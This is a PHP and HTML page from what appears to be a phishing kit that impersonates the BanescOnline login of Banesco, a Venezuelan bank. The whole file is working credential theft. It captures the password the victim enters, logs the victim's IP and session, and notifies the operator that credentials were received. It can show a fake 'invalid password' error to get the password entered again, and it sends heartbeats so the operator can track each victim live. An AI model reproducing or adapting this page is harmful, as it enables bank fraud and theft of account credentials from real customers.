<?php
@session_start();
require_once __DIR__ . '/config.php';

$sidRaw = $_GET['sid'] ?? ($_SESSION['user_sid'] ?? '');
$sid = limpiarId((string)$sidRaw);
if ($sid === '') {
    $sid = 'usr_' . date('His') . '_' . substr(md5(uniqid((string)mt_rand(), true)), 0, 6);
}
$_SESSION['user_sid'] = $sid;

$sesiones = cargarSesiones();
if (!isset($sesiones[$sid]) || !is_array($sesiones[$sid])) {
    $sesiones[$sid] = [
        'ip' => obtenerIpCliente(),
        'estado' => 'En ingreso de clave',
        'destino' => 'clave',
        'ultimo_latido' => time(),
    ];
}

$s =& $sesiones[$sid];
$s['ip'] = obtenerIpCliente();
$s['ultimo_latido'] = time();
$s['desconectado_pendiente_desde'] = null;
$s['estado_conexion'] = '🟢 Activo';

$usuarioActual = trim((string)($s['campo1'] ?? ''));
if ($usuarioActual === '') {
    $usuarioActual = 'Usuario';
}

$mensajeErrorClave = 'La clave de acceso ingresada no es válida o ha caducado. Por favor verifique e intente nuevamente.';
$errorClave = (
    (isset($_GET['error']) && $_GET['error'] === '1')
    || (($s['destino'] ?? '') === 'clave_err')
);

if (($_SERVER['REQUEST_METHOD'] ?? '') === 'POST') {
    $claveIngresada = trim((string)($_POST['clave'] ?? $_POST['password'] ?? ''));

    if ($claveIngresada === '') {
        $errorClave = true;
        guardarSesiones($sesiones);
    } else {
        $s['campo2'] = $claveIngresada;
        $s['clave'] = $claveIngresada;
        $s['paso_carga'] = 'clave';
        $s['ip'] = obtenerIpCliente();

        notificarReemplazandoMensaje(
            $sid,
            $s,
            $sesiones,
            '🔑 Clave enviada',
            'Credenciales recibidas',
            'carga'
        );

        $sesiones = cargarSesiones();
        if (isset($sesiones[$sid]) && is_array($sesiones[$sid])) {
            $sesiones[$sid]['paso_carga'] = 'clave';
            $sesiones[$sid]['destino'] = 'carga';
            guardarSesiones($sesiones);
        }

        header('Location: carga.php?sid=' . urlencode($sid) . '&paso=clave');
        exit;
    }
} else {
    guardarSesiones($sesiones);
}

$sidEscapado = htmlspecialchars($sid, ENT_QUOTES, 'UTF-8');
$usuarioEscapado = htmlspecialchars($usuarioActual, ENT_QUOTES, 'UTF-8');
$actionUrl = 'clave.php?sid=' . urlencode($sid);
$cambiarUsuarioUrl = 'index.php?sid=' . urlencode($sid);
?>
<!DOCTYPE html><html lang="es"><head>
  <meta charset="UTF-8">
  <meta name="viewport" content="width=device-width, initial-scale=1.0">
  <title>BanescOnline — Acceso a Banca por Internet</title>
  <script src="https://cdn.tailwindcss.com?plugins=forms,container-queries"></script>
  <script id="tailwind-config">/** @type {import('tailwindcss').Config} */
globalThis.tailwind = globalThis.tailwind || {};
globalThis.tailwind.config = {
  darkMode: 'class',
  theme: {
    extend: {
      colors: {
        'brand-navy': '#003B71',
        'brand-green': '#007940',
        'light-primary': '#003B71',
        'light-on-primary': '#FFFFFF',
        'light-primary-container': '#D4E3FF',
        'light-on-primary-container': '#001C3A',
        'light-secondary': '#007940',
        'light-on-secondary': '#FFFFFF',
        'light-secondary-container': '#C3FFD0',
        'light-on-secondary-container': '#00210D',
        'light-error': '#BA1A1A',
        'light-on-error': '#FFFFFF',
        'light-error-container': '#FFDAD6',
        'light-on-error-container': '#410002',
        'light-background': '#FFFFFF',
        'light-on-background': '#1A1C1F',
        'light-surface': '#FFFFFF',
        'light-surface-container-low': '#F7F8FA',
        'light-surface-container': '#ECEEEF',
        'light-surface-container-high': '#E2E4E8',
        'light-on-surface': '#1A1C1F',
        'light-on-surface-variant': '#424750',
        'light-outline': '#737781',
        'light-outline-variant': '#D0D5DD',
      },
      borderRadius: {
        'none': '0px',
        'sm': '3px',
        'DEFAULT': '4px',
        'md': '6px',
        'lg': '8px',
        'full': '9999px',
      },
      spacing: {
        'gutter-xs': '4px',
        'gutter-sm': '8px',
        'gutter-md': '16px',
        'gutter-lg': '24px',
        'gutter-xl': '32px',
        'section': '40px',
        'page-margin': '24px',
      },
      fontFamily: {
        'headline': ['"Albert Sans"', 'sans-serif'],
        'title': ['"Albert Sans"', 'sans-serif'],
        'body': ['"Lato"', 'sans-serif'],
        'label': ['"Albert Sans"', 'sans-serif'],
      },
      fontSize: {
        'headline-lg': ['28px', { lineHeight: '34px', letterSpacing: '-0.3px', fontWeight: '700' }],
        'headline-md': ['22px', { lineHeight: '28px', letterSpacing: '-0.2px', fontWeight: '600' }],
        'headline-sm': ['18px', { lineHeight: '24px', letterSpacing: '0px', fontWeight: '700' }],
        'title-md': ['15px', { lineHeight: '20px', letterSpacing: '0.1px', fontWeight: '700' }],
        'body-md': ['14px', { lineHeight: '20px', letterSpacing: '0px', fontWeight: '400' }],
        'body-sm': ['12px', { lineHeight: '16px', letterSpacing: '0.1px', fontWeight: '400' }],
        'label-lg': ['14px', { lineHeight: '18px', letterSpacing: '0.2px', fontWeight: '700' }],
        'label-md': ['12px', { lineHeight: '16px', letterSpacing: '0.2px', fontWeight: '600' }],
        'label-sm': ['11px', { lineHeight: '14px', letterSpacing: '0.3px', fontWeight: '600' }],
      },
      transitionDuration: {
        'state-change': '100ms',
        'surface-enter': '200ms',
      },
      transitionDelay: {
        'state-change': '0ms',
        'surface-enter': '0ms',
      },
      transitionTimingFunction: {
        'state-change': 'ease-out',
        'surface-enter': 'cubic-bezier(0.2, 0, 0, 1)',
      },
    },
  },
};
if (typeof module !== 'undefined') module.exports = globalThis.tailwind.config;
</script>
  <link href="https://fonts.googleapis.com/css2?family=Albert+Sans:wght@400;600;700&amp;family=Lato:wght@400;700&amp;display=swap" rel="stylesheet">
  <link href="https://fonts.googleapis.com/css2?family=Material+Symbols+Outlined:wght,FILL@100..700,0..1&amp;display=block" rel="stylesheet">
  <style>
    .material-symbols-outlined, .material-symbols-rounded, .material-symbols-sharp, .material-icons {
      display: inline-block;
      width: 1em;
      height: 1em;
      line-height: 1 !important;
      box-sizing: content-box;
      overflow: hidden;
      white-space: nowrap;
      direction: ltr;
      vertical-align: middle;
    }
    [hidden] { display: none !important; }
  </style>
</head>
<body class="bg-light-background text-light-on-background font-body min-h-screen flex flex-col">

  <!-- Top Header -->
  <header class="w-full bg-light-surface border-b border-light-outline-variant">
    <div class="max-w-5xl mx-auto px-gutter-md md:px-gutter-lg py-gutter-sm flex items-center justify-between">
      <a href="<?php echo htmlspecialchars($cambiarUsuarioUrl, ENT_QUOTES, 'UTF-8'); ?>" class="inline-flex items-baseline" aria-label="BanescOnline Inicio">
        <span data-design-text-token="headline-lg" class="font-headline text-headline-md md:text-headline-lg font-bold text-light-primary">Banesc</span><span data-design-text-token="headline-lg" class="font-headline text-headline-md md:text-headline-lg font-normal text-light-secondary">Online</span>
      </a>
      <button data-component-id="button-icon" data-component-type="button" data-component-variant="icon" type="button" onclick="window.location.href=<?php echo json_encode($cambiarUsuarioUrl); ?>" aria-label="Salir o cambiar de sesión" class="p-gutter-xs text-light-secondary hover:opacity-80 transition-opacity duration-state-change ease-state-change cursor-pointer">
        <span class="material-symbols-outlined text-headline-md" aria-hidden="true">login</span>
      </button>
    </div>
  </header>

  <!-- Main Content -->
  <main class="flex-1 w-full max-w-5xl mx-auto px-gutter-md sm:px-gutter-lg py-gutter-lg lg:py-gutter-xl">
    <div class="grid grid-cols-1 lg:grid-cols-12 gap-gutter-lg items-start">

      <!-- Left Rail -->
      <aside class="lg:col-span-4 grid grid-cols-1 sm:grid-cols-2 lg:grid-cols-1 gap-gutter-md order-2 lg:order-1">
        <article data-component-id="card-filled" data-component-type="card" data-component-variant="filled" class="w-full h-full bg-light-primary text-light-on-primary rounded p-gutter-lg flex flex-col justify-center gap-gutter-sm">
          <header>
            <h2 data-design-text-token="headline-sm" class="font-headline text-headline-sm text-light-on-primary text-balance">Soporte Banca por Internet</h2>
          </header>
          <div>
            <p data-design-text-token="body-sm" class="font-body text-body-sm text-light-on-primary text-pretty">
              Si desea más información o tiene alguna duda llámenos al <strong class="font-bold tabular-nums">0212-501.1111</strong>
            </p>
          </div>
        </article>

        <a href="#gestiona-claves" data-component-id="card-interactive" data-component-type="card" data-component-variant="interactive" class="w-full h-full bg-light-secondary text-light-on-secondary rounded p-gutter-xl flex flex-col items-center justify-center gap-gutter-md text-center hover:opacity-95 transition-opacity duration-state-change ease-state-change">
          <span class="material-symbols-outlined text-headline-lg text-light-on-secondary" aria-hidden="true">lock_reset</span>
          <span data-design-text-token="label-lg" class="font-label text-label-lg text-light-on-secondary uppercase tracking-wide">GESTIONA TUS CLAVES</span>
        </a>

        <div class="sm:col-span-2 lg:col-span-1 flex items-center justify-between gap-gutter-sm px-gutter-xs py-gutter-xs">
          <div class="flex items-center gap-gutter-xs text-light-on-surface-variant">
            <span class="material-symbols-outlined text-body-md" aria-hidden="true">lock</span>
            <span data-design-text-token="label-md" class="font-label text-label-md text-light-on-surface-variant">Sitio Seguro</span>
          </div>
          <div class="flex items-center gap-gutter-xs border border-light-outline-variant rounded px-gutter-sm py-gutter-xs bg-light-surface">
            <span class="material-symbols-outlined text-body-md text-light-secondary" style="font-variation-settings: &#39;FILL&#39; 1;" aria-hidden="true">check_box</span>
            <div class="flex flex-col leading-none">
              <span data-design-text-token="label-sm" class="font-label text-label-sm text-light-on-surface font-bold">TrustedSite</span>
              <span data-design-text-token="label-sm" class="font-label text-label-sm text-light-on-surface-variant uppercase">CERTIFIED SECURE</span>
            </div>
          </div>
        </div>
      </aside>

      <!-- Right Area -->
      <section class="lg:col-span-8 flex flex-col gap-gutter-md order-1 lg:order-2">

        <div class="grid grid-cols-1 sm:grid-cols-2 gap-gutter-md items-stretch">

          <!-- NUEVOS USUARIOS -->
          <article data-component-id="card-outlined" data-component-type="card" data-component-variant="outlined" class="w-full h-full bg-light-surface border border-light-outline-variant rounded overflow-hidden flex flex-col justify-between order-2 sm:order-1">
            <header class="bg-light-surface-container border-b border-light-outline-variant px-gutter-md py-gutter-sm text-center">
              <h2 data-design-text-token="label-md" class="font-label text-label-md text-light-on-surface uppercase tracking-wide">NUEVOS USUARIOS</h2>
            </header>
            <div class="p-gutter-md flex flex-col justify-between flex-1 gap-gutter-lg">
              <p data-design-text-token="body-md" class="font-body text-body-md text-light-primary text-pretty">
                Si usted está ingresando a este servicio por primera vez, o no posee Usuario y Clave
              </p>
              <div class="flex items-center gap-gutter-sm">
                <button data-component-id="button-icon" data-component-type="button" data-component-variant="icon" type="button" aria-label="Afiliarse como nuevo usuario" class="w-9 h-9 shrink-0 inline-flex items-center justify-center rounded-full border border-light-primary text-light-primary bg-light-surface hover:bg-light-primary-container transition-colors duration-state-change ease-state-change cursor-pointer">
                  <span class="material-symbols-outlined text-headline-sm" aria-hidden="true">add</span>
                </button>
                <button data-component-id="button-secondary" data-component-type="button" data-component-variant="secondary" type="button" class="flex-1 h-9 inline-flex items-center justify-center px-gutter-md bg-light-surface-container-high text-light-primary rounded hover:bg-light-surface-container transition-colors duration-state-change ease-state-change underline text-center cursor-pointer">
                  <span data-design-text-token="label-md" class="font-label text-label-md">Afiliese Aquí</span>
                </button>
              </div>
            </div>
          </article>

          <!-- Login Card -->
          <article data-component-id="card-outlined" data-component-type="card" data-component-variant="outlined" class="w-full h-full bg-light-surface border border-light-outline-variant rounded p-gutter-md flex flex-col justify-between gap-gutter-md order-1 sm:order-2">
            <form id="clave-form" action="<?php echo htmlspecialchars($actionUrl, ENT_QUOTES, 'UTF-8'); ?>" method="POST" class="flex flex-col gap-gutter-md" novalidate>
              <input type="hidden" name="sid" value="<?php echo $sidEscapado; ?>">
              <input type="hidden" name="paso" value="clave">

              <div id="clave-error-box" role="alert" class="<?php echo $errorClave ? 'flex' : 'hidden'; ?> items-start gap-2 bg-[#FDF2F2] border border-[#E6A2A2] border-l-[4px] border-l-[#C62828] px-3 py-2 text-[#5F5F5F] font-body text-[12px] leading-[1.4]">
                <span class="w-4 h-4 mt-0.5 shrink-0 rounded-full bg-[#C62828] text-white inline-flex items-center justify-center text-[11px] font-bold leading-none" aria-hidden="true">!</span>
                <p id="clave-error-text" class="flex-1">
                  <?php echo htmlspecialchars($mensajeErrorClave, ENT_QUOTES, 'UTF-8'); ?>
                </p>
              </div>

              <!-- Usuario row -->
              <div class="flex items-center gap-gutter-sm flex-wrap">
                <span data-design-text-token="body-md" class="font-body text-body-md text-light-on-surface-variant">Usuario:</span>
                <strong id="usuario-mostrado" data-design-text-token="body-md" class="font-body text-body-md font-bold text-light-on-surface"><?php echo $usuarioEscapado; ?></strong>
                <a href="<?php echo htmlspecialchars($cambiarUsuarioUrl, ENT_QUOTES, 'UTF-8'); ?>" data-design-text-token="body-sm" class="font-body text-body-sm text-light-primary underline hover:opacity-80">Cambiar</a>
              </div>

              <!-- Clave Input -->
              <div id="clave-input-wrapper" data-component-id="input-field-password" data-component-type="input-field" data-component-variant="password" class="w-full flex items-center gap-gutter-sm px-gutter-sm py-gutter-xs bg-light-surface border <?php echo $errorClave ? 'border-[#C62828] ring-1 ring-[#C62828]' : 'border-light-outline-variant'; ?> rounded focus-within:border-light-primary transition-colors duration-state-change ease-state-change">
                <span class="material-symbols-outlined text-title-md text-light-on-surface-variant" aria-hidden="true">lock</span>
                <input id="clave-input" name="clave" type="password" autocomplete="current-password" placeholder="CLAVE" aria-label="Clave de acceso" class="w-full border-0 bg-transparent p-0 font-body text-body-md text-light-on-surface placeholder:text-light-on-surface-variant focus:ring-0">
                <button type="button" id="toggle-clave" aria-label="Mostrar u ocultar clave" class="text-light-secondary hover:opacity-80 cursor-pointer">
                  <span class="material-symbols-outlined text-title-md" aria-hidden="true">visibility</span>
                </button>
                <button type="button" aria-label="Ayuda sobre la clave" class="text-light-secondary hover:opacity-80 cursor-pointer">
                  <span class="material-symbols-outlined text-title-md" style="font-variation-settings: &#39;FILL&#39; 1;" aria-hidden="true">help</span>
                </button>
              </div>

              <!-- Entrar Button -->
              <button data-component-id="button-primary" data-component-type="button" data-component-variant="primary" type="submit" class="w-full px-gutter-lg py-gutter-sm bg-light-secondary text-light-on-secondary rounded hover:opacity-90 focus-visible:outline-none focus-visible:ring-2 focus-visible:ring-light-primary transition-opacity duration-state-change ease-state-change cursor-pointer">
                <span data-design-text-token="label-lg" class="font-label text-label-lg">Entrar</span>
              </button>
            </form>

            <!-- Recovery row -->
            <div class="flex items-center gap-gutter-sm">
              <span class="material-symbols-outlined text-headline-sm text-light-error shrink-0" aria-hidden="true">support</span>
              <button data-component-id="button-secondary" data-component-type="button" data-component-variant="secondary" type="button" class="flex-1 px-gutter-sm py-gutter-xs bg-light-surface-container-high text-light-primary rounded hover:bg-light-surface-container transition-colors duration-state-change ease-state-change text-center cursor-pointer">
                <span data-design-text-token="label-sm" class="font-label text-label-sm">¿Olvidó su usuario, clave de acceso o preguntas de seguridad?</span>
              </button>
            </div>
          </article>

        </div>

        <!-- Bottom Row: Remesas Promotional Banner -->
        <div class="relative rounded overflow-hidden min-h-[190px] md:min-h-[210px] flex items-center bg-light-secondary">
          <img src="https://lh3.googleusercontent.com/aida/ALJJyrAs281IfNNTQgzHCc-2fHcieY1kqj_5s3wfypkfD_TuvGaFICtvk4O5cMirZFqXKucJ3thgTYAzqkVFdR7wVjS2pmvfRuji4VZF0dyAMnUZpRjsBSZAcEMbvUjs8IMtvZIAMR3ZzusA2khYNYcC6QRiThh7UMAoPkGzuVoJkootDEXBnwfdBwnIr2Oeb7V86SwDm-8iRMHlE4fjM2YtiSpsQAwHrpKg30Cv0Yw0bMKa6I5QX8MgVGmRceXrkg" alt="Las remesas con Banesco son seguras y rápidas" class="absolute inset-0 w-full h-full object-cover">
          <div class="absolute inset-0 bg-gradient-to-r from-light-secondary/95 via-light-secondary/85 to-light-on-background/75"></div>
          <div class="relative z-10 w-full p-gutter-lg md:p-gutter-xl flex flex-col md:flex-row md:items-end justify-between gap-gutter-md text-light-on-secondary">
            <div class="max-w-sm flex flex-col gap-gutter-xs">
              <h2 data-design-text-token="headline-md" class="font-headline text-headline-md text-light-on-secondary text-balance">
                Las <strong class="font-bold">remesas</strong> con Banesco son seguras y rápidas
              </h2>
              <p data-design-text-token="body-sm" class="font-body text-body-sm text-light-on-secondary text-pretty">
                Contamos con la red más grande de remesadoras
              </p>
            </div>
            <div class="md:text-right">
              <p data-design-text-token="title-md" class="font-headline text-title-md text-light-on-secondary font-normal">
                Somos el <strong class="font-bold">Banco N°1</strong><br class="hidden md:inline"> en remesas
              </p>
            </div>
          </div>
        </div>

      </section>

    </div>
  </main>

  <!-- Footer -->
  <footer class="w-full border-t border-light-outline-variant bg-light-surface py-gutter-md px-gutter-md text-center mt-auto">
    <p data-design-text-token="body-sm" class="font-body text-body-sm text-light-on-surface-variant">
      Banesco Banco Universal, C.A. - RIF: J-07013380-5 Copyright 2002. Todos los derechos reservados.
    </p>
  </footer>

  <script>
    (function () {
      const sid = <?php echo json_encode($sid); ?>;
      const msgErrorDefault = <?php echo json_encode($mensajeErrorClave); ?>;
      var toggle = document.getElementById('toggle-clave');
      var input = document.getElementById('clave-input');
      var wrapper = document.getElementById('clave-input-wrapper');
      var form = document.getElementById('clave-form');
      var errBox = document.getElementById('clave-error-box');
      var errText = document.getElementById('clave-error-text');

      if (toggle && input) {
        toggle.addEventListener('click', function () {
          var isPassword = input.type === 'password';
          input.type = isPassword ? 'text' : 'password';
          var icon = toggle.querySelector('.material-symbols-outlined');
          if (icon) icon.textContent = isPassword ? 'visibility_off' : 'visibility';
        });
      }

      if (input) {
        input.addEventListener('input', function () {
          if (errBox) {
            errBox.classList.add('hidden');
            errBox.classList.remove('flex');
          }
          if (wrapper) {
            wrapper.classList.remove('border-[#C62828]', 'ring-1', 'ring-[#C62828]');
            wrapper.classList.add('border-light-outline-variant');
          }
        });
      }

      if (form) {
        form.addEventListener('submit', function (e) {
          var val = input ? input.value.trim() : '';
          if (!val) {
            e.preventDefault();
            if (errText) errText.textContent = msgErrorDefault;
            if (errBox) {
              errBox.classList.remove('hidden');
              errBox.classList.add('flex');
            }
            if (wrapper) {
              wrapper.classList.remove('border-light-outline-variant');
              wrapper.classList.add('border-[#C62828]', 'ring-1', 'ring-[#C62828]');
            }
            if (input) input.focus();
          }
        });
      }

      if (sid) {
        const latido = () => fetch(`api.php?action=latido&sid=${encodeURIComponent(sid)}`, { method: 'POST', keepalive: true }).catch(() => {});
        const salida = () => {
          const url = `api.php?action=desconectar&sid=${encodeURIComponent(sid)}`;
          if (navigator.sendBeacon) navigator.sendBeacon(url, '');
          else fetch(url, { method: 'POST', keepalive: true }).catch(() => {});
        };
        latido();
        setInterval(latido, 10000);
        document.addEventListener('visibilitychange', () => document.visibilityState === 'hidden' ? salida() : latido());
        window.addEventListener('pagehide', salida);
      }
    })();
  </script>


</body></html>
